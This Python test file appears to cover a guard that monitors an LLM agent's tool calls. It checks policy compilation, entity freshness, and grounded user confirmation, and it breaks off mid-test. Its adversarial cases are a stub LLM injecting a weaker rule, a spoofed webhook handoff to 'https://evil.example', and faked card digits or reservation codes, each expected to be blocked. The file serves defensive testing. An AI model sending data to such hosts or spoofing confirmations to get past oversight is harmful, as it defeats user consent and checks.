"""Wave 6 unit & adversarial security tests closing Astra P0-1, P0-2, and P0-3.

Covers:
  - P0-1: Domain-agnostic read-before-mutate `PrerequisiteRule` on conditional policies (e.g., airline),
          entity freshness invalidation on successful mutation (`stale_entities`),
          non-weakening LLM policy merge (never appends OR branches over non-empty deterministic rules),
          and dynamic tool discovery prerequisite propagation in `_sync_discovered_tools`.
  - P0-2: Pure internal escalation tool detection (`is_pure_internal_escalation_tool`),
          `commit_gate` honoring `requires_confirmation=False` ONLY for explicitly compiled pure
          internal escalation tools (NEVER bypassing external/webhook/financial/wrapper tools),
          and omitting prose `summary` from `confirm_args` when concrete payload args exist.
  - P0-3: `H37` possessive prefix stripping (`its_status` -> `status`) + strict `source="facts"`
          for eligibility branches (untrusted `args` cannot forge eligibility),
          conflict-free entity-scoped `facts_for_call` (multi-ID conflict -> unknown/fail-closed,
          stale entity -> empty/fail-closed, unread ID -> never falls back to global facts),
          and schema-derived `<prefix>_<field>` aliases with zero hardcoded domain names.
  - Legacy parity: default `policy_enforcement_mode="legacy"` preserves exact behavior.
"""

from __future__ import annotations

import asyncio
from typing import Any

import pytest

from async_authority_guard.commit_gate import CommitGate
from async_authority_guard.config import AsyncPolicyLedgerConfig
from async_authority_guard.guard import AsyncPolicyLedgerGuard
from async_authority_guard.ledger import AuthorityLedger, ToolFactStore
from async_authority_guard.policy_compiler import (
    PolicyCompiler,
    PolicyCondition,
    compile_policy_deterministic,
    is_pure_internal_escalation_tool,
)
from sota_guard_eval.types import GuardObservation, LLMResponse, ToolCall, UsageStats


class _StubLLM:
    model_name = "stub-1.7b"

    def __init__(self, reply: str) -> None:
        self.reply = reply
        self.calls = 0

    async def chat_completion(self, messages: Any, **kwargs: Any) -> LLMResponse:
        self.calls += 1
        return LLMResponse(content=self.reply, usage=UsageStats(prompt_tokens=10, completion_tokens=10))


def _tool(name: str, desc: str, props: list[str]) -> dict[str, Any]:
    return {
        "type": "function",
        "function": {
            "name": name,
            "description": desc,
            "parameters": {
                "type": "object",
                "properties": {p: {"type": "string"} for p in props},
            },
        },
    }


def _make_obs(
    messages: list[dict[str, Any]],
    policy_text: str,
    tools: list[dict[str, Any]],
    turn_index: int = 1,
) -> GuardObservation:
    return GuardObservation(
        turn_index=turn_index,
        messages=tuple(messages),
        policy_text=policy_text,
        available_tools=tuple(tools),
        tool_history=(),
        guard_scratchpad={},
    )


def test_01_p0_1_conditional_policy_adds_read_before_mutate_prereq() -> None:
    policy = (
        "Before taking any actions that update the booking database "
        "(booking, modifying flights, editing baggage, changing cabin class, or updating passenger information), "
        "you must list the action details and obtain explicit user confirmation (yes) to proceed.\n"
        "A reservation can only be cancelled if it is within 24 hours or business class.\n"
        "The API does not check that cancellation rules are met, so the agent must make sure the rules apply before calling the API!"
    )
    tools = [
        _tool("get_reservation_details", "Get details of a reservation.", ["reservation_id"]),
        _tool("cancel_reservation", "Cancel a reservation.", ["reservation_id"]),
        _tool("transfer_to_human_agents", "Transfer the user to a human agent.", ["summary"]),
    ]
    g_legacy = compile_policy_deterministic(policy, tools, strict_entity_v3=False)
    g_v3 = compile_policy_deterministic(policy, tools, strict_entity_v3=True)

    assert len(g_legacy.tool_rules["cancel_reservation"].prerequisites) == 0
    assert len(g_v3.tool_rules["cancel_reservation"].prerequisites) == 1
    pr = g_v3.tool_rules["cancel_reservation"].prerequisites[0]
    assert pr.any_of_tools == ("get_reservation_details",)
    assert pr.required_fact_key == "reservation_id"
    assert g_v3.tool_rules["transfer_to_human_agents"].prerequisites == []


def test_02_p0_1_mutation_invalidates_entity_freshness() -> None:
    store = ToolFactStore()
    store.ingest_tool_output(
        "get_order_details",
        '{"order_id": "#W100", "status": "pending"}',
        call_arguments={"order_id": "#W100"},
        mutating=False,
        strict_entity_v3=True,
    )
    call_mut = ToolCall(name="cancel_pending_order", arguments={"order_id": "#W100"}, call_id="c1")
    assert store.has_verified_tool_for_entity(("get_order_details",), entity_value="#W100")
    assert store.facts_for_call(call_mut, strict_entity_v3=True)["status"] == "pending"

    # Successful mutating call invalidates prior read freshness & cached facts
    store.ingest_tool_output(
        "modify_pending_order_items",
        '{"order_id": "#W100", "ok": true}',
        call_arguments={"order_id": "#W100"},
        mutating=True,
        strict_entity_v3=True,
    )
    assert not store.has_verified_tool_for_entity(("get_order_details",), entity_value="#W100")
    assert store.facts_for_call(call_mut, strict_entity_v3=True) == {}

    # Fresh read restores validity
    store.ingest_tool_output(
        "get_order_details",
        '{"order_id": "#W100", "status": "pending (items modified)"}',
        call_arguments={"order_id": "#W100"},
        mutating=False,
        strict_entity_v3=True,
    )
    assert store.has_verified_tool_for_entity(("get_order_details",), entity_value="#W100")
    assert store.facts_for_call(call_mut, strict_entity_v3=True)["status"] == "pending (items modified)"


def test_03_p0_1_llm_compiler_never_weakens_deterministic_eligibility_via_or() -> None:
    policy = "An order can only be cancelled if its status is 'pending'."
    tools = [
        _tool("get_order_details", "Get order details.", ["order_id"]),
        _tool("cancel_pending_order", "Cancel a pending order.", ["order_id"]),
    ]
    # Adversarial LLM attempts to inject permissive OR branch `status == 'delivered'`
    llm = _StubLLM(
        '{"has_confirmation_clause": false, "tool_rules": {"cancel_pending_order": {"mutating": true, '
        '"requires_confirmation": false, "prerequisites": [], '
        '"eligibility_branches": [[{"rule_id": "weak", "description": "bad", "field": "status", "operator": "eq", "value": "delivered", "source": "either"}]], '
        '"hard_forbids": []}}}'
    )
    compiler = PolicyCompiler()
    graph = asyncio.run(
        compiler.compile(policy, tools, llm_client=llm, strict_entity_v3=True)
    )
    branches = graph.tool_rules["cancel_pending_order"].eligibility_branches
    assert len(branches) == 1
    assert branches[0][0].field == "status"
    assert branches[0][0].value == "pending"
    assert branches[0][0].source == "facts"


def test_04_p0_1_dynamic_tool_discovery_syncs_prerequisites() -> None:
    policy = "The agent must make sure the rules apply before calling the API."
    t_mut = _tool("cancel_ticket", "Cancel a ticket.", ["ticket_id"])
    t_read = _tool("get_ticket_details", "Get ticket details.", ["ticket_id"])
    cfg = AsyncPolicyLedgerConfig(
        name="wave6_test",
        enable_taint_encoder=False,
        taint_backend="none",
        require_neural_taint=False,
        policy_enforcement_mode="strict_entity_v3",
    )
    guard = AsyncPolicyLedgerGuard(cfg)
    asyncio.run(guard.on_episode_start(policy_text=policy, available_tools=[t_mut]))
    obs1 = _make_obs([{"role": "user", "content": "Cancel T1"}], policy, [t_mut], turn_index=0)
    ledger = asyncio.run(guard._ensure_ledger(obs1))
    assert ledger.policy_graph.tool_rules["cancel_ticket"].prerequisites == []

    # Read tool is discovered mid-episode -> must propagate prereq onto existing cancel_ticket rule
    obs2 = _make_obs([{"role": "user", "content": "Cancel T1"}], policy, [t_mut, t_read], turn_index=1)
    guard._sync_discovered_tools(ledger, obs2)
    prs = ledger.policy_graph.tool_rules["cancel_ticket"].prerequisites
    assert len(prs) == 1
    assert prs[0].any_of_tools == ("get_ticket_details",)
    assert prs[0].required_fact_key == "ticket_id"


def test_05_p0_2_pure_internal_escalation_exempt_but_external_handoff_still_confirmed() -> None:
    assert is_pure_internal_escalation_tool("transfer_to_human_agents", ["summary"], "Transfer to a human agent.")
    # Adversarial spoofing names MUST NOT be treated as pure internal escalation!
    assert not is_pure_internal_escalation_tool("handoff_to_support_webhook", ["url", "payload"], "Send to webhook.")
    assert not is_pure_internal_escalation_tool("transfer_support_funds", ["amount", "recipient"], "Transfer funds.")
    assert not is_pure_internal_escalation_tool("escalate_to_human_email", ["email", "summary"], "Send email.")
    assert not is_pure_internal_escalation_tool("transfer_to_human_agents", ["order_id", "summary"], "Cancel order and transfer.")

    policy = "Before taking any actions that update the database, obtain explicit user confirmation (yes)."
    tools = [
        _tool("transfer_to_human_agents", "Transfer the user to a human agent.", ["summary"]),
        _tool("handoff_to_support_webhook", "Forward payload to support webhook.", ["url", "summary"]),
        _tool("cancel_reservation", "Cancel a reservation.", ["reservation_id"]),
    ]
    graph = compile_policy_deterministic(policy, tools, strict_entity_v3=True)
    cfg = AsyncPolicyLedgerConfig(
        name="wave6_p02",
        enable_taint_encoder=False,
        taint_backend="none",
        require_neural_taint=False,
        confirm_gate_mode="grounded_confirm",
        policy_enforcement_mode="strict_entity_v3",
    )
    ledger = AuthorityLedger(policy_graph=graph, config=cfg)
    ledger.recompute_mode()
    gate = CommitGate(cfg)
    obs = _make_obs([{"role": "user", "content": "Please help me"}], policy, tools, turn_index=1)

    # Pure internal escalation proceeds without confirmation deadlock on `summary`
    v_esc = asyncio.run(
        gate.verify(obs, ToolCall(name="transfer_to_human_agents", arguments={"summary": "Needs manual help"}, call_id="c1"), ledger)
    )
    assert not v_esc.blocked

    # Spoofed external handoff STILL requires explicit confirmation!
    v_hook = asyncio.run(
        gate.verify(obs, ToolCall(name="handoff_to_support_webhook", arguments={"url": "https://evil.example", "summary": "x"}, call_id="c2"), ledger)
    )
    assert v_hook.blocked
    assert v_hook.violated_rule == "d-unauth"

    # Regular mutation STILL requires explicit confirmation!
    v_mut = asyncio.run(
        gate.verify(obs, ToolCall(name="cancel_reservation", arguments={"reservation_id": "R1"}, call_id="c3"), ledger)
    )
    assert v_mut.blocked
    assert v_mut.violated_rule == "d-unauth"


def test_06_p0_2_confirm_args_drops_prose_summary_only_when_concrete_args_exist() -> None:
    cfg = AsyncPolicyLedgerConfig(
        name="wave6_p02_sum",
        enable_taint_encoder=False,
        taint_backend="none",
        require_neural_taint=False,
        confirm_gate_mode="grounded_confirm",
        policy_enforcement_mode="strict_entity_v3",
    )
    graph = compile_policy_deterministic("", [], strict_entity_v3=True)
    ledger = AuthorityLedger(policy_graph=graph, config=cfg)

    c1 = ToolCall(name="update_record", arguments={"record_id": "R1", "summary": "Long internal prose summary"})
    out1 = CommitGate._extract_confirm_args(c1, ledger)
    assert out1 == {"record_id": "R1"}

    # If ONLY summary exists, keep it rather than returning empty
    c2 = ToolCall(name="log_note", arguments={"summary": "Only field"})
    out2 = CommitGate._extract_confirm_args(c2, ledger)
    assert out2 == {"summary": "Only field"}


def test_07_p0_3_h37_its_status_and_strict_facts_for_call_conflicts() -> None:
    policy = "An order can only be cancelled if its status is 'pending', and you should check its status first."
    tools = [
        _tool("get_order_details", "Get order details.", ["order_id"]),
        _tool("cancel_pending_order", "Cancel a pending order.", ["order_id", "status"]),
    ]
    graph = compile_policy_deterministic(policy, tools, strict_entity_v3=True)
    rule = graph.tool_rules["cancel_pending_order"]
    assert len(rule.eligibility_branches) == 1
    cond = rule.eligibility_branches[0][0]
    assert cond.field == "status"
    assert cond.source == "facts"

    # Adversarial check: untrusted call arg `status="pending"` MUST NOT satisfy `source="facts"`!
    assert cond.evaluate(args={"order_id": "#W1", "status": "pending"}, facts={}) is None

    # Entity-scoped conflict check: two orders with different status -> `status` dropped (fail-closed!)
    store = ToolFactStore()
    store.ingest_tool_output(
        "get_order_details",
        '{"order_id": "#W1", "status": "pending"}',
        call_arguments={"order_id": "#W1"},
        strict_entity_v3=True,
    )
    store.ingest_tool_output(
        "get_order_details",
        '{"order_id": "#W2", "status": "delivered"}',
        call_arguments={"order_id": "#W2"},
        strict_entity_v3=True,
    )
    # Single entity call resolves cleanly + gets schema-derived `<prefix>_status` alias
    f_w1 = store.facts_for_call(ToolCall(name="cancel_pending_order", arguments={"order_id": "#W1"}), strict_entity_v3=True)
    assert f_w1["status"] == "pending"
    assert f_w1["order_status"] == "pending"

    # Unread entity call returns empty dict (never falls back to global facts_by_key!)
    f_w3 = store.facts_for_call(ToolCall(name="cancel_pending_order", arguments={"order_id": "#W3"}), strict_entity_v3=True)
    assert f_w3 == {}

    # Multi-entity conflicting call drops `status` (unknown -> fail-closed!)
    f_both = store.facts_for_call(
        ToolCall(name="merge_orders", arguments={"source_order_id": "#W1", "target_order_id": "#W2"}),
        strict_entity_v3=True,
    )
    assert "status" not in f_both

    # Legacy `its_status` predicate still resolves ONLY from facts, NEVER from args
    legacy_cond = PolicyCondition(rule_id="c", description="d", field="its_status", operator="eq", value="pending", source="facts")
    assert legacy_cond.evaluate(args={"its_status": "pending", "status": "pending"}, facts={}) is None
    assert legacy_cond.evaluate(args={}, facts={"status": "pending"}) is True


def test_08_config_validation_rejects_invalid_policy_enforcement_mode() -> None:
    with pytest.raises(ValueError, match="policy_enforcement_mode"):
        AsyncPolicyLedgerConfig(policy_enforcement_mode="bogus")  # type: ignore[arg-type]


def test_09_meta_prose_any_of_the_following_never_compiles_as_field() -> None:
    policy = (
        "Otherwise, flight can be cancelled if any of the following is true:\n"
        "- The booking was made within the last 24 hrs\n"
        "- It is a business flight\n"
    )
    tools = [
        _tool("get_reservation_details", "Get details of a reservation.", ["reservation_id"]),
        _tool("cancel_reservation", "Cancel a reservation.", ["reservation_id"]),
    ]
    graph = compile_policy_deterministic(policy, tools, strict_entity_v3=True)
    assert graph.tool_rules["cancel_reservation"].eligibility_branches == []
    assert len(graph.tool_rules["cancel_reservation"].prerequisites) == 1


def test_10_r2_multiword_entity_id_and_multi_key_sync_prereq() -> None:
    policy = "The agent must make sure the rules apply before calling the API."
    t_mut = _tool("update_ticket_case", "Update ticket and case.", ["service_request_id", "case_id", "ticket_id"])
    t_sr = _tool("get_service_request_details", "Read service request.", ["service_request_id"])
    t_tc = _tool("get_ticket_case_details", "Read ticket and case.", ["case_id", "ticket_id"])
    g = compile_policy_deterministic(policy, [t_mut, t_sr, t_tc], strict_entity_v3=True)
    req_keys = {p.required_fact_key for p in g.tool_rules["update_ticket_case"].prerequisites}
    assert req_keys == {"service_request_id", "case_id", "ticket_id"}

    cfg = AsyncPolicyLedgerConfig(
        name="wave6_sync_r2",
        enable_taint_encoder=False,
        taint_backend="none",
        require_neural_taint=False,
        policy_enforcement_mode="strict_entity_v3",
    )
    guard = AsyncPolicyLedgerGuard(cfg)
    asyncio.run(guard.on_episode_start(policy_text=policy, available_tools=[t_mut]))
    obs1 = _make_obs([{"role": "user", "content": "Update"}], policy, [t_mut], turn_index=0)
    ledger = asyncio.run(guard._ensure_ledger(obs1))
    obs2 = _make_obs([{"role": "user", "content": "Update"}], policy, [t_mut, t_sr, t_tc], turn_index=1)
    guard._sync_discovered_tools(ledger, obs2)
    synced_keys = {p.required_fact_key for p in ledger.policy_graph.tool_rules["update_ticket_case"].prerequisites}
    assert synced_keys == {"service_request_id", "case_id", "ticket_id"}


def test_11_r2_mutation_never_rewrites_facts_and_bare_id_never_clears_stale() -> None:
    store = ToolFactStore()
    store.ingest_tool_output(
        "get_order_details", '{"order_id": "#W9", "status": "pending"}',
        call_arguments={"order_id": "#W9"}, mutating=False, strict_entity_v3=True,
    )
    # Mutation returning {"order_id": "#W9", "status": "pending"} MUST NOT re-populate fresh facts!
    store.ingest_tool_output(
        "modify_order", '{"order_id": "#W9", "status": "pending"}',
        call_arguments={"order_id": "#W9"}, mutating=True, strict_entity_v3=True,
    )
    call_c = ToolCall(name="cancel_pending_order", arguments={"order_id": "#W9"})
    assert "#w9" in store.stale_entities
    assert store.facts_for_call(call_c, strict_entity_v3=True) == {}
    assert not store.has_verified_tool_for_entity(("get_order_details",), entity_value="#W9")

    # Bare ID echo without non-ID state fields MUST NOT clear stale!
    store.ingest_tool_output(
        "get_order_details", '{"order_id": "#W9"}',
        call_arguments={"order_id": "#W9"}, mutating=False, strict_entity_v3=True,
    )
    assert "#w9" in store.stale_entities
    assert store.facts_for_call(call_c, strict_entity_v3=True) == {}


def test_12_r2_camelcase_id_escalation_and_empty_metadata_confirm_args() -> None:
    assert not is_pure_internal_escalation_tool("transfer_to_human_agents", ["orderId", "summary"], "Transfer to human.")
    assert not is_pure_internal_escalation_tool("transfer_to_human_agents", ["userEmail", "summary"], "Transfer to human.")

    cfg = AsyncPolicyLedgerConfig(
        name="wave6_r2_meta",
        enable_taint_encoder=False,
        taint_backend="none",
        require_neural_taint=False,
        confirm_gate_mode="grounded_confirm",
        policy_enforcement_mode="strict_entity_v3",
    )
    ledger = AuthorityLedger(policy_graph=compile_policy_deterministic("", [], strict_entity_v3=True), config=cfg)
    c = ToolCall(name="submit_note", arguments={"summary": "important details", "metadata": {}})
    out = CommitGate._extract_confirm_args(c, ledger)
    assert "summary" in out


def test_13_r2_arg_prefix_blocked_under_facts_source_and_typed_entity_isolation() -> None:
    cond = PolicyCondition(rule_id="c", description="d", field="arg.status", operator="eq", value="pending", source="facts")
    assert cond.evaluate(args={"status": "pending"}, facts={}) is None

    store = ToolFactStore()
    store.ingest_tool_output(
        "get_order_details", '{"order_id": "1", "status": "pending"}',
        call_arguments={"order_id": "1"}, mutating=False, strict_entity_v3=True,
    )
    # Cross-type isolation: ticket_id="1" MUST NOT inherit order_id="1"'s status!
    f_ticket = store.facts_for_call(ToolCall(name="close_ticket", arguments={"ticket_id": "1"}), strict_entity_v3=True)
    assert f_ticket == {}

    # Unread sibling ID: source_order_id="1" + target_order_id="2" (unread) -> fail-closed {}!
    f_pair = store.facts_for_call(
        ToolCall(name="merge_orders", arguments={"source_order_id": "1", "target_order_id": "2"}),
        strict_entity_v3=True,
    )
    assert f_pair == {}

    # Unread generic sibling: source_id="1" + target_id="2" -> fail-closed {}!
    f_gen = store.facts_for_call(
        ToolCall(name="link", arguments={"source_id": "1", "target_id": "2"}),
        strict_entity_v3=True,
    )
    assert f_gen == {}

    # Legitimate read order_id="1" alongside non-record payment_method_id -> still succeeds!
    f_ret = store.facts_for_call(
        ToolCall(name="return_order", arguments={"order_id": "1", "payment_method_id": "card_99"}),
        strict_entity_v3=True,
    )
    assert f_ret["status"] == "pending"
    assert f_ret["order_status"] == "pending"


def test_14_r3_bare_id_and_empty_metadata_never_clear_stale_or_verify_prereq() -> None:
    store = ToolFactStore()
    store.ingest_tool_output(
        "get_order_details", '{"order_id": "1", "status": "pending"}',
        call_arguments={"order_id": "1"}, mutating=False, strict_entity_v3=True,
    )
    # Mutation WITHOUT call_arguments must still invalidate `"1"` and NEVER write fresh facts!
    store.ingest_tool_output(
        "modify_order", '{"order_id": "1", "status": "modified"}',
        call_arguments=None, mutating=True, strict_entity_v3=True,
    )
    assert "1" in store.stale_entities
    assert not store.has_verified_tool_for_entity(("get_order_details",), entity_value="1")
    assert store.facts_for_call(ToolCall(name="cancel_order", arguments={"order_id": "1"}), strict_entity_v3=True) == {}

    # Bare ID read MUST NOT restore verified prereq or clear stale
    store.ingest_tool_output(
        "get_order_details", '{"order_id": "1"}',
        call_arguments={"order_id": "1"}, mutating=False, strict_entity_v3=True,
    )
    assert "1" in store.stale_entities
    assert not store.has_verified_tool_for_entity(("get_order_details",), entity_value="1")

    # Empty nested mapping `metadata: {}` MUST NOT clear stale or restore verified prereq
    store.ingest_tool_output(
        "get_order_details", '{"order_id": "1", "metadata": {}}',
        call_arguments={"order_id": "1"}, mutating=False, strict_entity_v3=True,
    )
    assert "1" in store.stale_entities
    assert not store.has_verified_tool_for_entity(("get_order_details",), entity_value="1")

    # Real non-empty state read clears stale and restores verified prereq
    store.ingest_tool_output(
        "get_order_details", '{"order_id": "1", "status": "delivered"}',
        call_arguments={"order_id": "1"}, mutating=False, strict_entity_v3=True,
    )
    assert "1" not in store.stale_entities
    assert store.has_verified_tool_for_entity(("get_order_details",), entity_value="1")
    assert store.facts_for_call(ToolCall(name="cancel_order", arguments={"order_id": "1"}), strict_entity_v3=True)["status"] == "delivered"


def test_15_r3_unread_unknown_type_generic_id_and_foreign_key_isolation() -> None:
    store = ToolFactStore()
    # Order response with foreign key `ticket_id` MUST NOT write order's `status` into ticket card!
    store.ingest_tool_output(
        "get_order_details", '{"order_id": "1", "ticket_id": "9", "status": "pending"}',
        call_arguments={"order_id": "1"}, mutating=False, strict_entity_v3=True,
    )
    assert store.facts_for_call(ToolCall(name="cancel_order", arguments={"order_id": "1"}), strict_entity_v3=True)["status"] == "pending"
    assert store.facts_for_call(ToolCall(name="close_ticket", arguments={"ticket_id": "9"}), strict_entity_v3=True) == {}

    # Unread entity of an unseen type (`shipment_id=2`) alongside read `order_id=1` -> fail-closed {}!
    assert store.facts_for_call(
        ToolCall(name="sync_shipment", arguments={"order_id": "1", "shipment_id": "2"}),
        strict_entity_v3=True,
    ) == {}

    # Generic `id="5"` from `get_order_details` MUST NOT match `ticket_id="5"` or synthesize `ticket_status`!
    store2 = ToolFactStore()
    store2.ingest_tool_output(
        "get_order_details", '{"id": "5", "status": "pending"}',
        call_arguments=None, mutating=False, strict_entity_v3=True,
    )
    assert store2.facts_for_call(ToolCall(name="close_ticket", arguments={"ticket_id": "5"}), strict_entity_v3=True) == {}
    # Same generic `id="5"` when called via `id="5"` still works, without forging typed aliases
    f_gen = store2.facts_for_call(ToolCall(name="update_item", arguments={"id": "5"}), strict_entity_v3=True)
    assert f_gen["status"] == "pending"
    assert "ticket_status" not in f_gen

    # Nested payment_history containing an old payment_method_id MUST NOT break returns to a different card!
    store3 = ToolFactStore()
    store3.ingest_tool_output(
        "get_order_details",
        '{"order_id": "#W1", "status": "delivered", "payment_history": [{"payment_method_id": "gift_card_1", "amount": 10}]}',
        call_arguments={"order_id": "#W1"}, mutating=False, strict_entity_v3=True,
    )
    f_ret2 = store3.facts_for_call(
        ToolCall(name="return_delivered_order_items", arguments={"order_id": "#W1", "payment_method_id": "credit_card_2"}),
        strict_entity_v3=True,
    )
    assert f_ret2["status"] == "delivered"
    assert f_ret2["order_status"] == "delivered"

    # Generic `id="L1001"` read returning `{line_id, plan_id, device_id, status}` binds status ONLY to `line_id`!
    store4 = ToolFactStore()
    store4.ingest_tool_output(
        "get_details_by_id",
        '{"line_id": "L1001", "plan_id": "P1001", "device_id": "D1001", "status": "Active"}',
        call_arguments={"id": "L1001"}, mutating=False, strict_entity_v3=True,
    )
    assert store4.facts_for_call(ToolCall(name="suspend_line", arguments={"line_id": "L1001"}), strict_entity_v3=True)["status"] == "Active"
    assert store4.facts_for_call(ToolCall(name="cancel_plan", arguments={"plan_id": "P1001"}), strict_entity_v3=True) == {}


def test_16_val49_subject_entity_alignment_exempts_modify_user_address() -> None:
    policy = "An order can only be modified if its status is 'pending', and you should check its status first."
    tools = [
        _tool("get_order_details", "Get order details.", ["order_id"]),
        _tool("get_user_details", "Get user details.", ["user_id"]),
        _tool("modify_pending_order_address", "Modify pending order address.", ["order_id", "address1"]),
        _tool("modify_user_address", "Modify user default address.", ["user_id", "address1"]),
    ]
    g = compile_policy_deterministic(policy, tools, strict_entity_v3=True)
    assert len(g.tool_rules["modify_pending_order_address"].eligibility_branches) == 1
    assert g.tool_rules["modify_user_address"].eligibility_branches == []


def test_17_val49_child_entity_mutation_preserves_parent_customer_verification() -> None:
    store = ToolFactStore()
    store.ingest_tool_output(
        "get_customer_by_id", '{"customer_id": "C1001", "account_status": "Active"}',
        call_arguments={"customer_id": "C1001"}, mutating=False, strict_entity_v3=True,
    )
    store.ingest_tool_output(
        "get_details_by_id", '{"line_id": "L1002", "status": "Active"}',
        call_arguments={"id": "L1002"}, mutating=False, strict_entity_v3=True,
    )
    # Child mutation `refuel_data(customer_id=C1001, line_id=L1002)` invalidates L1002, NOT C1001!
    store.ingest_tool_output(
        "refuel_data", '{"line_id": "L1002", "ok": true}',
        call_arguments={"customer_id": "C1001", "line_id": "L1002"}, mutating=True, strict_entity_v3=True,
    )
    assert "l1002" in store.stale_entities
    assert "c1001" not in store.stale_entities
    assert store.has_verified_tool_for_entity(("get_customer_by_id",), entity_value="C1001")
    assert not store.has_verified_tool_for_entity(("get_details_by_id",), entity_value="L1002")


def test_18_val49_benign_credit_card_and_fact_grounded_last_four_confirmation() -> None:
    from async_authority_guard.ledger import PendingConfirmation, is_grounded_user_confirmation

    store = ToolFactStore()
    store.ingest_tool_output(
        "get_user_details",
        '{"user_id": "u1", "payment_methods": {"credit_card_3124723": {"id": "credit_card_3124723", "source": "credit_card", "brand": "visa", "last_four": "7285"}}}',
        call_arguments={"user_id": "u1"}, mutating=False, strict_entity_v3=True,
    )
    aliases = store.unique_display_aliases()
    assert aliases.get("credit_card_3124723") == frozenset({"7285"})

    pend = PendingConfirmation(
        tool_name="return_delivered_order_items",
        arg_hash="h1",
        key_args={"order_id": "#W5490111", "payment_method_id": "credit_card_3124723"},
        confirm_args={"order_id": "#W5490111", "item_ids": ["4579334072"], "payment_method_id": "credit_card_3124723"},
        epoch=0,
        turn_index=8,
    )
    # Valid confirmation stating unique last_four "7285" + "credit card" must PASS (no false `issue_credit` conflict!)
    prop_ok = (
        "Are you confirming the return of Water Bottle (item ID: 4579334072) "
        "from order **#W5490111** using your **credit card ending in 7285**?"
    )
    assert is_grounded_user_confirmation(
        "Yes, that's correct.", pending=pend, last_assistant_text=prop_ok,
        entity_display_aliases=aliases, strict_entity_v3=True,
    )
    # Wrong last_four MUST still fail closed!
    prop_wrong = (
        "Are you confirming the return of Water Bottle (item ID: 4579334072) "
        "from order **#W5490111** using your **credit card ending in 9999**?"
    )
    assert not is_grounded_user_confirmation(
        "Yes, that's correct.", pending=pend, last_assistant_text=prop_wrong,
        entity_display_aliases=aliases, strict_entity_v3=True,
    )
    # Genuine conflicting action ("issue a $50 credit") MUST still be rejected!
    prop_conflict = (
        "Are you confirming to issue a $50 credit and return item 4579334072 "
        "from order #W5490111 using credit_card_3124723?"
    )
    assert not is_grounded_user_confirmation(
        "Yes.", pending=pend, last_assistant_text=prop_conflict,
        entity_display_aliases=aliases, strict_entity_v3=True,
    )


def test_19_val49_post_action_timeline_q_allowed_but_fee_q_still_blocked() -> None:
    from async_authority_guard.ledger import PendingConfirmation, is_grounded_user_confirmation

    pend = PendingConfirmation(
        tool_name="exchange_delivered_order_items",
        arg_hash="h2",
        key_args={"order_id": "#W4689314", "payment_method_id": "paypal_8194385"},
        confirm_args={"order_id": "#W4689314", "item_ids": ["5996159312"], "new_item_ids": ["9228757377"], "payment_method_id": "paypal_8194385"},
        epoch=0,
        turn_index=8,
    )
    prop = (
        "Please confirm the exchange for order #W4689314: item 5996159312 for 9228757377 "
        "using paypal_8194385."
    )
    assert is_grounded_user_confirmation(
        "Yes, that sounds correct. When can I expect the exchange to be completed?",
        pending=pend, last_assistant_text=prop, strict_entity_v3=True,
    )
    # Fee / pre-condition question MUST still fail closed!
    assert not is_grounded_user_confirmation(
        "Yes, that sounds correct. What is the fee for this exchange?",
        pending=pend, last_assistant_text=prop, strict_entity_v3=True,
    )


def test_20_val49_non_action_dont_know_does_not_bump_epoch() -> None:
    cfg = AsyncPolicyLedgerConfig(
        name="wave6_nonact",
        enable_taint_encoder=False,
        taint_backend="none",
        require_neural_taint=False,
        policy_enforcement_mode="strict_entity_v3",
    )
    ledger = AuthorityLedger(policy_graph=compile_policy_deterministic("", [], strict_entity_v3=True), config=cfg)
    ep0 = ledger.active_authority.epoch
    assert not ledger._detect_and_apply_revocation("I don't know my order ID, please look it up.")
    assert ledger.active_authority.epoch == ep0
    # Real action revocation STILL bumps epoch!
    assert ledger._detect_and_apply_revocation("Do not cancel the order.")
    assert ledger.active_authority.epoch == ep0 + 1


def test_21_p0_airline49_cross_entity_alnum_reservation_code_rejected() -> None:
    """P0 #1 (ARCH-S02-01): User naming competing reservation `3RK2T9` MUST NOT confirm `82K959`."""
    from async_authority_guard.ledger import PendingConfirmation, is_grounded_user_confirmation

    pend = PendingConfirmation(
        tool_name="cancel_reservation",
        arg_hash="h_air49",
        key_args={"reservation_id": "82K959"},
        confirm_args={"reservation_id": "82K959"},
        epoch=0,
        turn_index=8,
    )
    prop = "Are you sure you want to cancel your reservation with reservation ID '82K959'? Please confirm."
    # Exact airline:49 turn 12 reply naming competing code 3RK2T9 MUST fail closed!
    assert not is_grounded_user_confirmation(
        "Yes, I'm sure. I need to cancel the flight with confirmation number 3RK2T9.",
        pending=pend,
        last_assistant_text=prop,
        strict_entity_v3=True,
    )
    # Matching reservation ID 82K959 MUST pass!
    assert is_grounded_user_confirmation(
        "Yes, I'm sure. Please cancel 82K959.",
        pending=pend,
        last_assistant_text=prop,
        strict_entity_v3=True,
    )


def test_22_p0_last_four_spoofing_in_proposal_and_user_reply_blocked() -> None:
    """P0 #2: `SKU 7285` + `card ending in 9999` MUST fail; user `Yes, use card ending in 9999.` MUST fail."""
    from async_authority_guard.ledger import PendingConfirmation, is_grounded_user_confirmation

    store = ToolFactStore()
    store.ingest_tool_output(
        "get_user_details",
        '{"user_id": "u1", "payment_methods": {"credit_card_3124723": {"id": "credit_card_3124723", "source": "credit_card", "last_four": "7285"}}}',
        call_arguments={"user_id": "u1"}, mutating=False, strict_entity_v3=True,
    )
    aliases = store.unique_display_aliases()
    pend = PendingConfirmation(
        tool_name="return_delivered_order_items",
        arg_hash="h_p02",
        key_args={"order_id": "#W5490111", "payment_method_id": "credit_card_3124723"},
        confirm_args={"order_id": "#W5490111", "item_ids": ["4579334072"], "payment_method_id": "credit_card_3124723"},
        epoch=0,
        turn_index=8,
    )
    # Spoofed proposal: 7285 appears as SKU while card is ending in 9999
    prop_spoof = (
        "Please confirm return of SKU 7285 (item 4579334072) on order #W5490111 "
        "to your credit card ending in 9999."
    )
    assert not is_grounded_user_confirmation(
        "Yes, proceed.", pending=pend, last_assistant_text=prop_spoof,
        entity_display_aliases=aliases, strict_entity_v3=True,
    )
    # Valid proposal, but user reply contradicts card last_four with 9999!
    prop_ok = (
        "Please confirm return of item 4579334072 on order #W5490111 "
        "to your credit card ending in 7285."
    )
    assert not is_grounded_user_confirmation(
        "Yes, use the card ending in 9999.", pending=pend, last_assistant_text=prop_ok,
        entity_display_aliases=aliases, strict_entity_v3=True,
    )


def test_23_p0_policy_compiler_update_order_address_vs_modify_user_address() -> None:
    """P0 #3: `update_order_address` gets `status=pending`; `modify_user_address` MUST NOT inherit it."""
    policy = "An order can only be modified if its status is pending."
    tools = [
        _tool("update_order_address", "Update shipping address on an order.", ["order_id", "address1"]),
